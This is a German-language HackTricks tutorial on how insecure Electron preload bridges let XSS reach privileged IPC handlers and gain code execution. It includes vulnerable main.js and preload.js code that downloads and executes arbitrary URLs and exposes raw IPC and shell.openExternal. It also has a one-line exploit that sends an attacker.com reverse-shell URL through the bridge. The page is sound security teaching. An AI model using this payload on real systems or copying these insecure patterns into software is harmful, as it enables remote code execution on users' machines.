# Electron contextIsolation-RCE über IPC

{{#include ../../banners/hacktricks-training.md}}

Context isolation macht eine unsichere Preload-Bridge nicht sicher. Wenn ein Preload Renderer-Inhalten privilegierten IPC-Zugriff ermöglicht, kann ein XSS oder ein kompromittierter Renderer diese Bridge aufrufen. Ob daraus RCE folgt, hängt von der Validierung und den Berechtigungen des entsprechenden Main-Process-Handlers ab. Electron empfiehlt, pro Vorgang eine einzige, eng gefasste Methode bereitzustellen, IPC-Sender zu validieren und niemals rohe IPC-Primitiven offenzulegen.<sup>[[3]](#references)[[4]](#references)</sup>

**Die meisten dieser Beispiele stammen von hier:** [**https://www.youtube.com/watch?v=xILfQGkLXQo**](https://www.youtube.com/watch?v=xILfQGkLXQo). Weitere Informationen findest du im Video.<sup>[[1]](#references)</sup>

## Beispiel 0

Beispiel von [https://speakerdeck.com/masatokinugawa/how-i-hacked-microsoft-teams-and-got-150000-dollars-in-pwn2own?slide=21](https://speakerdeck.com/masatokinugawa/how-i-hacked-microsoft-teams-and-got-150000-dollars-in-pwn2own?slide=21) (diese Folien enthalten das vollständige Beispiel dafür, wie MS Teams XSS zu RCE ausnutzte; dies ist nur ein sehr einfaches Beispiel):<sup>[[2]](#references)</sup>

<figure><img src="../../images/image (9) (1) (1) (1) (1).png" alt=""><figcaption></figcaption></figure>

## Beispiel 1

Sieh dir an, wie `main.js` auf `getUpdate` lauscht und **jede übergebene URL herunterlädt und ausführt**.\
Sieh dir auch an, wie `preload.js` **jedes IPC-Ereignis von main offenlegt**.

```javascript
// Part of code of main.js
ipcMain.on("getUpdate", (event, url) => {
  console.log("getUpdate: " + url)
  mainWindow.webContents.downloadURL(url)
  mainWindow.download_url = url
})

mainWindow.webContents.session.on(
  "will-download",
  (event, item, webContents) => {
    console.log("downloads path=" + app.getPath("downloads"))
    console.log("mainWindow.download_url=" + mainWindow.download_url)
    url_parts = mainWindow.download_url.split("/")
    filename = url_parts[url_parts.length - 1]
    mainWindow.downloadPath = app.getPath("downloads") + "/" + filename
    console.log("downloadPath=" + mainWindow.downloadPath)
    // Set the save path, making Electron not to prompt a save dialog.
    item.setSavePath(mainWindow.downloadPath)

    item.on("updated", (event, state) => {
      if (state === "interrupted") {
        console.log("Download is interrupted but can be resumed")
      } else if (state === "progressing") {
        if (item.isPaused()) console.log("Download is paused")
        else console.log(`Received bytes: ${item.getReceivedBytes()}`)
      }
    })

    item.once("done", (event, state) => {
      if (state === "completed") {
        console.log("Download successful, running update")
        fs.chmodSync(mainWindow.downloadPath, 0755)
        var child = require("child_process").execFile
        child(mainWindow.downloadPath, function (err, data) {
          if (err) {
            console.error(err)
            return
          }
          console.log(data.toString())
        })
      } else console.log(`Download failed: ${state}`)
    })
  }
)
```

```javascript
// Part of code of preload.js
window.electronSend = (event, data) => {
  ipcRenderer.send(event, data)
}
```

Exploit:

```html
<script>
  electronSend("getUpdate", "https://attacker.com/path/to/revshell.sh")
</script>
```

## Beispiel 2

Wenn der Preload `shell.openExternal` ohne Prüfung des Schemas und des Ziels verfügbar macht, können vom Renderer kontrollierte Eingaben registrierte externe Handler starten. Ob dies zur Codeausführung führt, hängt von der Plattform, den installierten Handlern, dem Schema und der Electron-Version ab; beschränke dies auf eine explizite Allowlist erwarteter `https:`-Ziele.<sup>[[3]](#references)</sup>

```javascript
// Part of preload.js code
window.electronOpenInBrowser = (url) => {
  shell.openExternal(url)
}
```

## Beispiel 3

Wenn das Preload-Skript uneingeschränkte Kommunikation mit dem Hauptprozess ermöglicht, kann ein XSS beliebige Kanalnamen und Daten senden. Die Auswirkungen hängen von den registrierten IPC-Handlern und deren Autorisierungsprüfungen ab.

```javascript
window.electronListen = (event, cb) => {
  ipcRenderer.on(event, cb)
}

window.electronSend = (event, data) => {
  ipcRenderer.send(event, data)
}
```


## <span class="translation-source-anchor" id="references"></span>Quellen

- [1] [Workshop zum Hacken moderner Desktop-Apps mit XSS und RCE](https://www.youtube.com/watch?v=xILfQGkLXQo)
- [2] [Wie ich Microsoft Teams hackte und bei Pwn2Own 150.000 $ bekam](https://speakerdeck.com/masatokinugawa/how-i-hacked-microsoft-teams-and-got-150000-dollars-in-pwn2own)
- [3] [Electron — Sicherheitscheckliste](https://www.electronjs.org/docs/latest/tutorial/security)
- [4] [Electron — Context isolation und sichere API-Freigabe](https://www.electronjs.org/docs/latest/tutorial/context-isolation)

{{#include ../../banners/hacktricks-training.md}}
